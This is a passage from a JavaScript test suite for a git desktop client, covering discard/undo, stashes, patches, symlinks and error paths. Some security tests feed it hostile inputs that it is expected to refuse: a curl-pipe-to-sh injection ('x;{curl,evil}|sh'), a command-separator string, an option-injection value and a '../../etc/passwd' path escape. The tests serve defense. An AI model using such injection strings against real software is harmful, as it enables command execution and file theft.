  write(repo, 'crlf.txt', 'one\r\nCHANGED\r\n');
  write(repo, 'run.sh', '#!/bin/sh\necho changed\n');
  fs.rmSync(path.join(repo, 'gone.txt'));
  fs.rmSync(path.join(repo, 'link'));
  fs.symlinkSync('run.sh', path.join(repo, 'link'));
  fs.mkdirSync(path.join(repo, 'new'));
  write(repo, 'new/untracked.txt', 'new\n');
  const before = (await ops.status(repo)).unstaged.map((f) => f.path).sort();

  const kept = await ops.discard(repo, ['crlf.txt', 'run.sh', 'gone.txt', 'link'], false);
  const keptNew = await ops.discard(repo, ['new/untracked.txt'], true);
  assert.equal(read(repo, 'crlf.txt'), 'one\r\ntwo\r\n');
  assert.ok(!fs.existsSync(path.join(repo, 'new/untracked.txt')));
  await ops.restoreDiscarded(repo, [...kept, ...keptNew]);
  assert.equal(read(repo, 'crlf.txt'), 'one\r\nCHANGED\r\n');
  assert.equal(read(repo, 'run.sh'), '#!/bin/sh\necho changed\n');
  if (posix) assert.equal(fs.statSync(path.join(repo, 'run.sh')).mode & 0o777, 0o755);
  assert.ok(!fs.existsSync(path.join(repo, 'gone.txt')));
  assert.equal(fs.readlinkSync(path.join(repo, 'link')), 'run.sh');
  assert.equal(read(repo, 'new/untracked.txt'), 'new\n');
  assert.deepEqual((await ops.status(repo)).unstaged.map((f) => f.path).sort(), before);

  // edited after the discard: Undo refuses instead of overwriting the edit
  const again = await ops.discard(repo, ['crlf.txt'], false);
  write(repo, 'crlf.txt', 'edited after\n');
  await assert.rejects(ops.restoreDiscarded(repo, again), /crlf.txt has changed since it was discarded/);
  assert.equal(read(repo, 'crlf.txt'), 'edited after\n');
  await assert.rejects(
    ops.restoreDiscarded(repo, [{ path: 'x', blob: '--output=/tmp/x', after: null }]),
    /Invalid commit/,
  );

  // discard all, then Undo
  const all = await ops.discardAll(repo);
  assert.deepEqual((await ops.status(repo)).unstaged, []);
  assert.deepEqual((await ops.status(repo)).untracked, []);
  await ops.restoreDiscarded(repo, all);
  assert.equal(read(repo, 'crlf.txt'), 'edited after\n');
  assert.equal(read(repo, 'new/untracked.txt'), 'new\n');
  assert.ok(!fs.existsSync(path.join(repo, 'gone.txt')));
});

test('Stash & Checkout pops only its own stash: stashPush says when git saved nothing (skip-worktree), pop by sha finds it under newer stashes', async () => {
  const repo = path.join(tmp, 'stash-own');
  await init(repo);
  write(repo, 'f.txt', 'a\n');
  write(repo, 'g.txt', 'x\n');
  await commitAll(repo, 'base');
  await ops.createBranch(repo, 'other', undefined, false);
  write(repo, 'f.txt', 'b\n');
  await commitAll(repo, 'main 2');
  write(repo, 'g.txt', 'old\n');
  const older = await ops.stashPush(repo, 'older stash');
  assert.match(older, /^[0-9a-f]{40,64}$/);

  // only a skip-worktree file is changed: checkout refuses, and stash saves nothing
  await sh('git', ['-C', repo, 'update-index', '--skip-worktree', 'f.txt']);
  write(repo, 'f.txt', 'local\n');
  await assert.rejects(ops.checkout(repo, 'other'), /would be overwritten by checkout/);
  assert.equal(await ops.stashPush(repo, 'auto'), null);
  assert.deepEqual(
    (await ops.stashes(repo)).map((st) => st.name),
    ['older stash'],
  );
  await sh('git', ['-C', repo, 'update-index', '--no-skip-worktree', 'f.txt']);
  await ops.discard(repo, ['f.txt'], false);

  // pop by sha with a newer stash on top
  write(repo, 'g.txt', 'newer\n');
  await ops.stashPush(repo, 'newer stash');
  await ops.stashPopSha(repo, older);
  assert.equal(read(repo, 'g.txt'), 'old\n');
  assert.deepEqual(
    (await ops.stashes(repo)).map((st) => st.name),
    ['newer stash'],
  );
  await assert.rejects(ops.stashPopSha(repo, older), /no longer in the stash list/);
});

test('Apply Patch from a file: format-patch output as commits (authors and messages kept, local changes set aside and back), a diff to the working copy or staged and back out; one that does not apply changes nothing', async () => {
  const repo = path.join(tmp, 'apply-patch');
  await init(repo);
  write(repo, 'f.txt', 'a\nb\nc\n');
  write(repo, 'g.txt', 'x\n');
  await commitAll(repo, 'base');
  const base = (await ops.status(repo)).oid;
  write(repo, 'f.txt', 'a\nB\nc\n');
  await commitAll(repo, 'one');
  const one = (await ops.status(repo)).oid;
  write(repo, 'f.txt', 'a\nB\nC\n');
  await sh('git', ['-C', repo, 'commit', '-qam', 'two', '--author', 'Ada <ada@example.com>']);
  const head = (await ops.status(repo)).oid;
  const mbox = Buffer.from(await ops.formatPatches(repo, [one, head]));
  const diff = Buffer.from(await sh('git', ['-C', repo, 'diff', base, head]));
  await ops.reset(repo, base, 'hard');

  // as commits, with an unrelated change staged and another unstaged
  write(repo, 'g.txt', 'local\n');
  await ops.stage(repo, ['g.txt']);
  write(repo, 'h.txt', 'new\n');
  await ops.applyPatchFile(repo, mbox, 'commits');
  const log = await sh('git', ['-C', repo, 'log', '--format=%s|%an', '-2']);
  assert.equal(log, 'two|Ada\none|Test User\n');
  assert.equal(read(repo, 'f.txt'), 'a\nB\nC\n');
  assert.equal(read(repo, 'g.txt'), 'local\n');
  assert.equal(read(repo, 'h.txt'), 'new\n');
  await assert.rejects(ops.applyPatchFile(repo, mbox, 'commits', true), /undone with a reset/);

  // the same commits again conflict: aborted, nothing changed, no `am` left behind
  const tip = (await ops.status(repo)).oid;
  await assert.rejects(ops.applyPatchFile(repo, mbox, 'commits'), /Patch failed at|patch does not apply/);
  const after = await ops.status(repo);
  assert.equal(after.oid, tip);
  assert.equal(after.operation, null);
  assert.ok(!fs.existsSync(path.join(repo, '.git', 'rebase-apply')));
  assert.equal(read(repo, 'g.txt'), 'local\n');
  fs.rmSync(path.join(repo, 'h.txt'));
  await ops.reset(repo, base, 'hard');

  // a plain diff: working copy, then staged, each taken back out (Undo)
  await ops.applyPatchFile(repo, diff, 'working');
  assert.equal(read(repo, 'f.txt'), 'a\nB\nC\n');
  assert.equal((await ops.status(repo)).staged.length, 0);
  await ops.applyPatchFile(repo, diff, 'working', true);
  assert.equal(read(repo, 'f.txt'), 'a\nb\nc\n');
  await ops.applyPatchFile(repo, diff, 'staged');
  assert.deepEqual(
    (await ops.status(repo)).staged.map((f) => f.path),
    ['f.txt'],
  );
  await ops.applyPatchFile(repo, diff, 'staged', true);
  assert.equal((await ops.status(repo)).staged.length + (await ops.status(repo)).unstaged.length, 0);

  // all or nothing
  write(repo, 'f.txt', 'other\n');
  await assert.rejects(ops.applyPatchFile(repo, diff, 'working'), /patch does not apply/);
  assert.equal(read(repo, 'f.txt'), 'other\n');
  await assert.rejects(ops.applyPatchFile(repo, diff, 'sideways'), /Unknown way/);
  await assert.rejects(ops.applyPatchFile(repo, 'text', 'working'), /Empty patch/);
});

test('SHA-256 repositories: log, blame, external diff of the root commit, merge into a branch and back to a detached HEAD', async () => {
  const repo = path.join(tmp, 'sha256');
  await sh('git', ['init', '-q', '--object-format=sha256', repo]);
  const g = (...args) => sh('git', ['-C', repo, ...args]).then((o) => o.trim());
  write(repo, 'a.txt', 'one\n');
  await commitAll(repo, 'root');
  const [root] = await ops.log(repo);
  assert.equal(root.sha.length, 64);
  assert.equal((await ops.blame(repo, 'a.txt')).lines[0].text, 'one');

  const seen = path.join(tmp, 'sha256-seen');
  const tool = path.join(tmp, 'sha256-difftool.sh');
  fs.writeFileSync(tool, `#!/bin/sh\nprintf '%s|%s\\n' "$(cat "$1")" "$(cat "$2")" >> "${seen}"\n`, { mode: 0o755 });
  await g('config', 'difftool.fake.cmd', `"${tool}" "$LOCAL" "$REMOTE"`);
  setOptions({ diffTool: 'fake' });
  try {
    await ops.difftool(repo, 'a.txt', root.sha);
  } finally {
    setOptions({ diffTool: 'merge' });
  }
  assert.equal(read(tmp, 'sha256-seen'), '|one\n');

  const main = (await ops.status(repo)).branch;
  await ops.createBranch(repo, 'side', undefined, false);
  write(repo, 'a.txt', 'main\n');
  await commitAll(repo, 'main change');
  await g('switch', '-q', 'side');
  write(repo, 'a.txt', 'side\n');
  await commitAll(repo, 'side change');
  await g('switch', '-q', '--detach', root.sha);
  write(repo, 'dirty.txt', 'local\n');
  const r = await ops.mergeInto(repo, main, 'side');
  assert.ok(r.conflict);
  assert.equal(r.back, root.sha);
  await ops.mergeIntoAbort(repo, r.back, r.stash);
  assert.equal(await g('rev-parse', 'HEAD'), root.sha);
  assert.equal(read(repo, 'dirty.txt'), 'local\n');
});

test('paths are literal: [, *, ? in a file name never match other files (stage, discard, clean, stash, restore)', async () => {
  const repo = path.join(tmp, 'literal-paths');
  // A file name that is also a pattern matching starX.txt. Windows file names can't hold * or ?.
  const GLOB = posix ? 'star*.txt' : 'star[X].txt';
  await init(repo);
  fs.mkdirSync(path.join(repo, 'app', '[id]'), { recursive: true });
  fs.mkdirSync(path.join(repo, 'app', 'i'));
  write(repo, 'app/[id]/page.tsx', 'a\n');
  write(repo, 'app/i/page.tsx', 'b\n');
  write(repo, GLOB, 'c\n');
  write(repo, 'starX.txt', 'd\n');
  await commitAll(repo, 'init');
  const changed = async () => (await ops.status(repo)).unstaged.map((f) => f.path).sort();

  write(repo, 'app/[id]/page.tsx', 'a2\n');
  write(repo, 'app/i/page.tsx', 'b2\n');
  await ops.stage(repo, ['app/[id]/page.tsx']);
  assert.deepEqual(
    (await ops.status(repo)).staged.map((f) => f.path),
    ['app/[id]/page.tsx'],
  );
  await ops.unstage(repo, ['app/[id]/page.tsx']);
  await ops.discard(repo, ['app/[id]/page.tsx'], false);
  assert.deepEqual(await changed(), ['app/i/page.tsx']);

  write(repo, 'app/[id]/new.txt', 'x\n');
  write(repo, 'app/i/new.txt', 'y\n');
  await ops.discard(repo, ['app/[id]/new.txt'], true);
  assert.ok(fs.existsSync(path.join(repo, 'app/i/new.txt')), 'clean left the other untracked file');
  assert.ok(!fs.existsSync(path.join(repo, 'app/[id]/new.txt')));

  write(repo, GLOB, 'c2\n');
  write(repo, 'starX.txt', 'd2\n');
  await ops.stashFiles(repo, [GLOB], 'one file');
  assert.deepEqual(await changed(), ['app/i/page.tsx', 'starX.txt']);
  await ops.stashApplyFile(repo, 'stash@{0}', GLOB);
  assert.equal(read(repo, GLOB), 'c2\n');
  const head = (await ops.log(repo))[0].sha;
  await ops.restoreFromCommit(repo, head, [GLOB]);
  assert.equal(read(repo, 'starX.txt'), 'd2\n');
  await assert.rejects(ops.restoreFromCommit(repo, head, ['nope[1].txt']), (e) => !/:\(literal\)/.test(e.message));
});

test("the user's git config can't change what the app parses: log.showSignature, diff.noprefix, color.ui", async () => {
  const repo = path.join(tmp, 'config-safe');
  await init(repo);
  const key = path.join(tmp, 'config-safe-key');
  await sh('ssh-keygen', ['-q', '-t', 'ed25519', '-N', '', '-f', key]);
  for (const [k, v] of [
    ['gpg.format', 'ssh'],
    ['user.signingkey', `${key}.pub`],
    ['commit.gpgsign', 'true'],
    ['log.showSignature', 'true'],
    ['diff.noprefix', 'true'],
    ['color.ui', 'always'],
  ])
    await sh('git', ['-C', repo, 'config', k, v]);
  write(repo, 'a.txt', '1\n2\n3\n4\n5\n6\n7\n8\n9\n10\n');
  await commitAll(repo, 'signed');
  const [c] = await ops.log(repo);
  assert.match(c.sha, /^[0-9a-f]{40}$/);
  assert.equal(c.subject, 'signed');

  write(repo, 'a.txt', 'one\n2\n3\n4\n5\n6\n7\n8\n9\nten\n');
  const [file] = parseDiff(await ops.fileDiff(repo, 'a.txt', 'unstaged', 0));
  assert.equal(file.hunks.length, 2);
  await ops.applyPatch(repo, hunkPatch(file, file.hunks[0]), { cached: true });
  assert.equal(await sh('git', ['-C', repo, 'diff', '--cached', '--no-color', '--numstat']), '1\t1\ta.txt\n');
});

test('symlinks in a repository never let the app read or write files outside it (File View, save, edit, create, delete through a linked folder); links inside it still work', async () => {
  const repo = path.join(tmp, 'links');
  const outside = fs.mkdtempSync(path.join(tmp, 'outside-'));
  await init(repo);
  write(outside, 'secret.txt', 'secret\n');
  fs.symlinkSync(path.join(outside, 'secret.txt'), path.join(repo, 'notes.txt'));
  fs.symlinkSync(outside, path.join(repo, 'linked'));
  fs.symlinkSync(path.join(outside, 'missing.txt'), path.join(repo, 'dangling.txt'));
  write(repo, 'real.txt', 'real\n');
  fs.symlinkSync('real.txt', path.join(repo, 'alias.txt'));

  await assert.rejects(ops.fileText(repo, 'worktree', 'notes.txt'), /outside the repository/);
  assert.equal(await ops.fileBlob(repo, 'worktree', 'notes.txt'), null);
  await assert.rejects(ops.readFile(repo, 'linked/secret.txt'), /outside the repository/);
  await assert.rejects(ops.saveFile(repo, 'notes.txt', 'pwned\n'), /outside the repository/);
  await assert.rejects(ops.writeFile(repo, 'linked/secret.txt', 'pwned\n'), /outside the repository/);
  await assert.rejects(ops.writeFile(repo, 'dangling.txt', 'pwned\n'), /outside the repository/);
  await assert.rejects(ops.createFile(repo, 'linked/new/file.txt'), /outside the repository/);
  await assert.rejects(ops.deleteFile(repo, 'linked/secret.txt'), /outside the repository/);
  assert.equal(read(outside, 'secret.txt'), 'secret\n');
  assert.deepEqual(fs.readdirSync(outside), ['secret.txt']);

  // a link inside the repository, and deleting a link (not what it points to)
  assert.equal((await ops.fileText(repo, 'worktree', 'alias.txt')).text, 'real\n');
  await ops.saveFile(repo, 'alias.txt', 'edited\n');
  assert.equal(read(repo, 'real.txt'), 'edited\n');
  await ops.deleteFile(repo, 'notes.txt');
  assert.ok(!fs.existsSync(path.join(repo, 'notes.txt')));
  assert.equal(read(outside, 'secret.txt'), 'secret\n');
});

test('a symlinked .gitignore or .gitattributes (git ignores them, a clone still checks them out) is never read or written: Ignore, LFS track / untrack, LFS info', async () => {
  const repo = path.join(tmp, 'linked-rules');
  const outside = fs.mkdtempSync(path.join(tmp, 'outside-'));
  await init(repo);
  write(outside, '.zshrc', 'export A=1\n');
  write(outside, 'attrs', '*.psd filter=lfs diff=lfs merge=lfs -text\n');
  fs.symlinkSync(path.join(outside, '.zshrc'), path.join(repo, '.gitignore'));
  fs.symlinkSync(path.join(outside, 'attrs'), path.join(repo, '.gitattributes'));

  await assert.rejects(ops.ignore(repo, '/x;echo pwned'), /symbolic link/);
  await assert.rejects(ops.ignore(repo, ['/a', '/b']), /symbolic link/);
  await assert.rejects(ops.lfsTrack(repo, 'x;{curl,evil}|sh'), /symbolic link/);
  await assert.rejects(ops.lfsUntrack(repo, '*.psd'), /symbolic link/);
  assert.deepEqual((await ops.lfsInfo(repo)).patterns, []);
  assert.equal(read(outside, '.zshrc'), 'export A=1\n');
  assert.equal(read(outside, 'attrs'), '*.psd filter=lfs diff=lfs merge=lfs -text\n');

  // a link to a file inside the repository is refused too: git wouldn't read it
  fs.rmSync(path.join(repo, '.gitignore'));
  write(repo, 'rules.txt', '');
  fs.symlinkSync('rules.txt', path.join(repo, '.gitignore'));
  await assert.rejects(ops.ignore(repo, '/x'), /symbolic link/);
  assert.equal(read(repo, 'rules.txt'), '');
});

test('rejects option-injection names, path escapes, invalid branch names', async () => {
  const repo = path.join(tmp, 'validation');
  await init(repo);

  await assert.rejects(async () => ops.checkout(repo, '--orphan'), /Invalid name/);
  await assert.rejects(async () => ops.readFile(repo, '../../etc/passwd'), /outside/);
  await assert.rejects(() => ops.createBranch(repo, 'bad..name', undefined, false), /not a valid branch name/);
});

test('status names the operation in progress: merge, cherry-pick, revert', async () => {
  const r = path.join(tmp, 'operations');
  await init(r);
  const g = (...a) => require('node:child_process').execFileSync('git', a, { cwd: r, encoding: 'utf8', stdio: 'pipe' });
  const commit = (text, msg) => {
    write(r, 'f.txt', text);
    g('commit', '-qam', msg);
    return g('rev-parse', 'HEAD').trim();
  };
  write(r, 'f.txt', 'base\n');
  g('add', '-A');
  g('commit', '-qm', 'base');
  const main = g('branch', '--show-current').trim();
  g('switch', '-qc', 'side');
  const side = commit('side\n', 'side');
  g('switch', '-q', main);
  commit('main\n', 'main');
  let st = await ops.status(r);
  assert.deepEqual([st.operation, st.shallow], [null, false]);

  assert.throws(() => g('merge', '-q', 'side'));
  st = await ops.status(r);
  assert.deepEqual([st.operation, st.operationFrom, st.operationInto], ['merge', 'side', main]);
  g('merge', '--abort');

  assert.throws(() => g('cherry-pick', side));
  st = await ops.status(r);
  assert.deepEqual([st.operation, st.operationFrom], ['cherry-pick', 'side']);
  g('cherry-pick', '--abort');

  const later = commit('later\n', 'later');
  commit('latest\n', 'latest');
  assert.throws(() => g('revert', '--no-edit', later));
  st = await ops.status(r);
  assert.equal(st.operation, 'revert');
  g('revert', '--abort');
  assert.equal((await ops.status(r)).operation, null);
});

test('each git command gets its own credential prompt key, revoked when it ends; only network commands may be answered without asking', async () => {
  const { setAskpass } = require(APP + '/electron/git.js');
  const d = path.join(tmp, 'askpass-keys');
  await init(d);
  write(d, 'a.txt', '1\n');
  // The hook prints the key it was given, so the test can tell which command it ran in.
  fs.writeFileSync(path.join(d, '.git', 'hooks', 'pre-commit'), '#!/bin/sh\necho "$GITOCTA_ASKPASS_KEY" > hook-key\n', {
    mode: 0o755,
  });
  const grants = [];
  setAskpass((opts) => {
    const g = { ...opts, key: `key-${grants.length}`, revoked: false };
    grants.push(g);
    return { env: { GITOCTA_ASKPASS_KEY: g.key }, revoke: () => (g.revoked = true) };
  });
  try {
    await commitAll(d, 'one');
    const commit = grants.find((g) => g.command === 'commit');
    assert.equal(commit.auto, false);
    assert.equal(fs.readFileSync(path.join(d, 'hook-key'), 'utf8').trim(), commit.key);
    await sh('git', ['-C', d, 'remote', 'add', 'self', d]);
    await ops.fetch(d);
    assert.ok(grants.some((g) => g.command === 'fetch' && g.auto));
    assert.ok(
      grants.every((g) => g.revoked),
      'no key outlives its command',
    );
  } finally {
    setAskpass(null);
  }
});

// The failure paths: what each operation does when git refuses, a step after
// an automatic stash fails, or the repository is in an unusual state.
describe('when things go wrong', () => {
  const g = (cwd, ...a) => sh('git', ['-C', cwd, ...a]);
  let n = 0;
  const repo = async (files = { 'f.txt': 'one\n' }) => {
    const r = path.join(tmp, `wrong-${n++}`);
    await init(r);
    await g(r, 'symbolic-ref', 'HEAD', 'refs/heads/main');
    for (const [f, c] of Object.entries(files)) write(r, f, c);
    await commitAll(r, 'first');
    return r;
  };
  const head = (r, rev = 'HEAD') => g(r, 'rev-parse', rev).then((s) => s.trim());
  // A stand-in git that fails `match` (a regex on its arguments) with `message`.
  const failing = (name, match, message) => {
    const real = path.join(tmp, `${name}-real`);
    const file = path.join(tmp, name);
    return findGits().then(([{ path: bin }]) => {
      fs.writeFileSync(
        file,
        `#!/bin/sh\ncase "$*" in\n  ${match}) echo '${message}' >&2; exit 1 ;;\nesac\nexec '${bin}' "$@"\n`,
        { mode: 0o755 },
      );
      return { file, real };
    });
  };
  const usingGit = async (file, fn) => {
    setGitPath(file);
    try {
      return await fn();
    } finally {
      setGitPath(GIT_MODE);
    }
  };

  test('merge into another branch that cannot be checked out puts the local changes back', async () => {
    const r = await repo();
    write(r, 'f.txt', 'local\n');
    await assert.rejects(ops.mergeInto(r, 'main', 'nope', false));
    assert.equal(read(r, 'f.txt'), 'local\n');
    assert.equal((await g(r, 'stash', 'list')).trim(), '');
  });

  test('merge into another branch with something that is not a commit goes back and puts the changes back', async () => {
    const r = await repo();
    await g(r, 'branch', 'other');
    write(r, 'f.txt', 'local\n');
    await assert.rejects(ops.mergeInto(r, 'no-such-ref', 'other', false));
    assert.equal((await g(r, 'branch', '--show-current')).trim(), 'main');
    assert.equal(read(r, 'f.txt'), 'local\n');
  });

  test('rewording a commit with a merge after it is refused', async () => {
    const r = await repo();
    const first = await head(r);
    await g(r, 'switch', '-qc', 'side');
    write(r, 's.txt', 's\n');
    await commitAll(r, 'side');
    await g(r, 'switch', '-q', 'main');
    write(r, 'm.txt', 'm\n');
    await commitAll(r, 'main');
    await g(r, 'merge', '-q', '--no-edit', 'side');
    write(r, 'later.txt', 'x\n');
    await commitAll(r, 'later');
    const second = (await g(r, 'rev-list', '--reverse', 'HEAD')).split('\n')[1];
    assert.notEqual(second, first);
    await assert.rejects(ops.rewordCommit(r, second, 'new'), /There are merge commits after this one/);
  });

  test('the AI context names an operation in progress; there is no merge message outside a merge', async () => {
    const r = await repo();
    assert.equal(await ops.mergeMessage(r), '');
    await g(r, 'switch', '-qc', 'side');
    write(r, 'f.txt', 'side\n');
    await commitAll(r, 'side');
    await g(r, 'switch', '-q', 'main');
    write(r, 'f.txt', 'main\n');
    await commitAll(r, 'main');
    await assert.rejects(g(r, 'merge', 'side'));
    const ctx = await ops.llmContext(r);
    assert.match(JSON.stringify(ctx), /In progress: merge of side/);
  });

  test('files in another encoding: written back byte for byte, or refused when they cannot be', async () => {
    const r = await repo({ 'latin.txt': 'x\n' });
    setEncoding(r, 'windows-1252');
    try {
      await ops.saveFile(r, 'latin.txt', 'café\n');
      assert.deepEqual([...fs.readFileSync(path.join(r, 'latin.txt'))], [...Buffer.from('caf\xe9\n', 'latin1')]);
      await assert.rejects(ops.saveFile(r, 'latin.txt', '中\n'), /"中" can't be written in windows-1252/);
      setEncoding(r, 'x-no-such-encoding');
      await assert.rejects(ops.saveFile(r, 'latin.txt', 'a\n'), /Saving files isn't possible in x-no-such-encoding/);
      // An encoding the decoder doesn't know reads as UTF-8.
      write(r, 'latin.txt', 'plain\n');
      assert.match(await ops.blame(r, 'latin.txt').then(JSON.stringify), /plain|x/);
    } finally {
      setEncoding(r, '');
    }
  });

  test('Gitflow: finishing a release needs both branches; changes that clash afterwards stay in the stash', async () => {
    const r = await repo();
    await ops.gitflowInit(r, { master: 'main', develop: 'develop' });
    const cfg = await ops.gitflowConfig(r);
    await ops.gitflowStart(r, 'release', '2.0');
    await g(r, 'branch', '-D', cfg.master);
    await assert.rejects(ops.gitflowFinish(r, 'release', '2.0'), new RegExp(`${cfg.master} branch is required`));
    await g(r, 'branch', cfg.master, cfg.develop);
    // A change on the release that a local edit clashes with once finished.
    write(r, 'f.txt', 'release\n');
    await commitAll(r, 'release change');
    await g(r, 'switch', '-q', cfg.develop);
    write(r, 'f.txt', 'local edit\n');
    await assert.rejects(
      ops.gitflowFinish(r, 'release', '2.0'),
      /Finished, but reapplying your uncommitted changes caused conflicts/,
    );
  });

  test(
    'base detection without %(is-base) (git before 2.48) falls back to the default branch',
    { skip: !posix && 'shell stand-in' },
    async () => {
      const r = await repo();
      await g(r, 'switch', '-qc', 'topic');
      write(r, 't.txt', 't\n');
      await commitAll(r, 'topic');
      await g(r, 'reset', '-q', '--soft', 'HEAD~1');
      await commitAll(r, 'topic again');
      const { file } = await failing('git-no-is-base', '*is-base*', 'fatal: unknown field name: is-base');
      const cc = await usingGit(file, () => ops.conflictCheck(r, []));
      assert.equal(cc.base.name, 'main');
    },
  );

  test('a branch with unrelated history has nothing to compare against', async () => {
    const r = await repo();
    await g(r, 'switch', '-qc', 'topic');
    const orphan = (await g(r, 'commit-tree', '-m', 'unrelated', '4b825dc642cb6eb9a060e54bf8d69288fbee4904')).trim();
    await g(r, 'reset', '-q', '--hard', orphan);
    const cc = await ops.conflictCheck(r, []);
    assert.equal(cc.base.name, 'main');
    assert.deepEqual(cc.conflicts, []);
    assert.match(cc.error, /unrelated|refusing|merge/i);
  });

  test('focus branches: a pull request base on another remote, and a local branch with no upstream', async () => {
    const r = await repo();
    for (const remote of ['origin', 'upstream']) {
      await g(r, 'remote', 'add', remote, `https://example.com/${remote}.git`);
      await g(r, 'update-ref', `refs/remotes/${remote}/main`, 'HEAD');
      await g(r, 'update-ref', `refs/remotes/${remote}/dev`, 'HEAD');
    }
    await g(r, 'switch', '-qc', 'topic');
    await g(r, 'branch', '-u', 'upstream/main');
    let refs = await ops.autoFocusBranches(r, 'dev');
    assert.ok(refs.includes('refs/remotes/upstream/dev'), refs.join(' '));
    // No upstream: the PR base from the first remote that has it.
    await g(r, 'branch', '--unset-upstream');
    await g(r, 'update-ref', '-d', 'refs/remotes/upstream/dev');
    refs = await ops.autoFocusBranches(r, 'dev');
    assert.ok(refs.includes('refs/remotes/origin/dev'), refs.join(' '));
    assert.ok(refs.includes('refs/heads/topic'), refs.join(' '));
    // A local base without an upstream stands for itself.
    await g(r, 'branch', 'side');
    refs = await ops.autoFocusBranches(r, 'side');
    assert.ok(refs.includes('refs/heads/side'), refs.join(' '));
  });

  test('a range of commits: renamed files, and one file across the range', async () => {
    const r = await repo({ 'old.txt': 'one\ntwo\nthree\n' });
    const from = await head(r);
    await g(r, 'mv', 'old.txt', 'new.txt');
    await commitAll(r, 'rename');
    const files = await ops.rangeFiles(r, from, await head(r));
    assert.deepEqual(files, [{ status: 'R', path: 'new.txt', orig: 'old.txt' }]);
    const diff = await ops.rangeFileDiff(r, null, await head(r), 'new.txt');
    assert.match(diff, /\+one/);
  });

  test(
    'line history of a file whose name git quotes: the name read back, or the one asked for when it has octal escapes',
    { skip: !posix && 'tabs and control characters in names' },
    async () => {
      // Renamed since: each commit names the file as it was then.
      const r = await repo({ 'tab\tname.txt': 'a\nb\n' });
      write(r, 'tab\tname.txt', 'a\nB\n');
      await commitAll(r, 'change');
      await g(r, 'mv', 'tab\tname.txt', 'plain.txt');
      write(r, 'plain.txt', 'a\nC\n');
      await commitAll(r, 'rename');
      const list = await ops.lineHistory(r, 'plain.txt', 2, 2);
      assert.deepEqual(
        list.map((c) => c.path),
        ['plain.txt', 'tab\tname.txt', 'tab\tname.txt'],
      );
      // Octal escapes can't be read back: the name asked for.
      const name = 'odd\x01name.txt';
      const o = await repo({ [name]: 'a\nb\n' });
      write(o, name, 'a\nB\n');
      await commitAll(o, 'change');
      assert.ok((await ops.lineHistory(o, name, 2, 2)).every((c) => c.path === name));
    },
  );

  test("a recovery point when the index can't be copied fails", { skip: !posix && 'index as a folder' }, async () => {
    const r = await repo();
    const index = path.join(r, '.git', 'index');
    const saved = fs.readFileSync(index);
    fs.rmSync(index);
    fs.mkdirSync(index);
    try {
      await assert.rejects(ops.recoveryPoint(r, 'test'));
    } finally {
      fs.rmSync(index, { recursive: true });
      fs.writeFileSync(index, saved);
    }
  });

  test('creating a GPG key with a program that fails says so', { skip: !posix && 'shell stand-in' }, async () => {
    const r = await repo();
    const bad = path.join(tmp, 'gpg-fails');
    fs.writeFileSync(bad, '#!/bin/sh\necho "gpg: agent unavailable" >&2\nexit 2\n', { mode: 0o755 });
    await g(r, 'config', 'gpg.program', bad);
    await assert.rejects(ops.gpgGenerateKey(r, ''), /Couldn't create the GPG key\n\n.*agent unavailable/s);
  });

  test(
    'a stash list that cannot be written again says where the stashes are',
    { skip: !posix && 'shell stand-in' },
    async () => {
      const r = await repo();
      write(r, 'f.txt', 'a\n');
      await g(r, 'stash', 'push', '-qm', 'first');
      write(r, 'f.txt', 'b\n');
      await g(r, 'stash', 'push', '-qm', 'second');
      const { file } = await failing('git-no-store', '*stash\\ store*', 'fatal: cannot store');
      await assert.rejects(
        usingGit(file, () => ops.stashRename(r, 'stash@{0}', 'renamed')),
        /The stashes are safe as commits [0-9a-f]{10}, [0-9a-f]{10}; "git stash store <commit>" brings one back/,
      );
    },
  );

  test('working copy: a file that cannot be created, unstaging before the first commit, discarding with nothing tracked', async () => {
    const r = await repo();
    if (posix && process.getuid?.() !== 0) {
      fs.mkdirSync(path.join(r, 'locked'), { mode: 0o500 });
      try {
        await assert.rejects(ops.createFile(r, 'locked/new.txt'), { code: 'EACCES' });
      } finally {
        fs.chmodSync(path.join(r, 'locked'), 0o700);
      }
    }
    const empty = path.join(tmp, `wrong-${n++}`);
    await init(empty);
    await g(empty, 'symbolic-ref', 'HEAD', 'refs/heads/main');
    write(empty, 'a.txt', 'a\n');
    await g(empty, 'add', 'a.txt');
    await ops.unstageAll(empty);
    assert.equal((await g(empty, 'diff', '--cached', '--name-only')).trim(), '');
    await ops.discardAll(empty);
    assert.equal(fs.existsSync(path.join(empty, 'a.txt')), false);
  });

  test('trust a folder, unset a global setting, and count conflicts in the dashboard summary', async () => {
    const config = path.join(tmp, 'trust.gitconfig');
    fs.writeFileSync(config, '[user]\n\tname = Someone\n');
    const saved = process.env.GIT_CONFIG_GLOBAL;
    process.env.GIT_CONFIG_GLOBAL = config;
    try {
      await assert.rejects(trustFolder('relative/dir'), /Invalid folder/);
      await assert.rejects(trustFolder(path.join(tmp, 'a\nb')), /Invalid folder/);
      await assert.rejects(trustFolder(config), /is not a folder/);
      await trustFolder(tmp);
      assert.ok((await g(tmp, 'config', '--global', '--get-all', 'safe.directory')).split('\n').includes(tmp));
      await setGlobalConfig('user.name', '');
      assert.doesNotMatch(fs.readFileSync(config, 'utf8'), /Someone/);
    } finally {
      process.env.GIT_CONFIG_GLOBAL = saved;
    }
    const r = await repo();
    await g(r, 'switch', '-qc', 'side');
    write(r, 'f.txt', 'side\n');
    await commitAll(r, 'side');
    await g(r, 'switch', '-q', 'main');
    write(r, 'f.txt', 'main\n');
    await commitAll(r, 'main');
    await assert.rejects(g(r, 'merge', 'side'));
    const s = await repoSummary(r);
    assert.equal(s.conflicts, 1);
  });

  test('a new repository whose first commit a hook refuses says so', { skip: !posix && 'shell hook' }, async () => {
    const hooks = path.join(tmp, 'refusing-hooks');
    fs.mkdirSync(hooks, { recursive: true });
    fs.writeFileSync(path.join(hooks, 'pre-commit'), '#!/bin/sh\necho no >&2\nexit 1\n', { mode: 0o755 });
    const config = path.join(tmp, 'hooks.gitconfig');
    fs.writeFileSync(config, `[core]\n\thooksPath = ${hooks}\n`);
    const saved = process.env.GIT_CONFIG_GLOBAL;
    process.env.GIT_CONFIG_GLOBAL = config;
    try {
      const out = await createRepo(path.join(tmp, `wrong-${n++}`), { gitignore: 'node_modules\n' });
      assert.match(out.warning, /^The repository was created, but the initial commit failed: /);
    } finally {
      process.env.GIT_CONFIG_GLOBAL = saved;
    }
  });

  test('updating submodules is skipped in a repository without any', async () => {
    const r = await repo();
    setOptions({ submodules: true });
    try {
      await keepSubmodulesUpdated(r, 'pull');
    } finally {
      setOptions({ submodules: false });
    }
  });

  test('cherry pick with local changes in the way: stashed, then put back or kept', async () => {
